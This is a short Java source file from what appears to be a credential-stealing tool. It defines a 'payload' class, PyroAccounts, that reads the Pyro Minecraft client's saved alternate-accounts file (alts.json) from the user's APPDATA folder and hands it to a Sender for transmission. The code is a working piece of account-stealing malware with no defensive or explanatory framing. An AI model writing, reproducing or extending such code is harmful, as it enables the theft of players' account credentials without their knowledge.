package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;
import java.util.Optional;

public final class PyroAccounts implements Payload
{
    @Override
    public void execute() throws Exception
    {
        Optional<File> file = FileUtil.getFile(System.getenv("APPDATA") + "\\.minecraft\\" + "Pyro\\alts.json");
        file.ifPresent(Sender::send);
    }
}
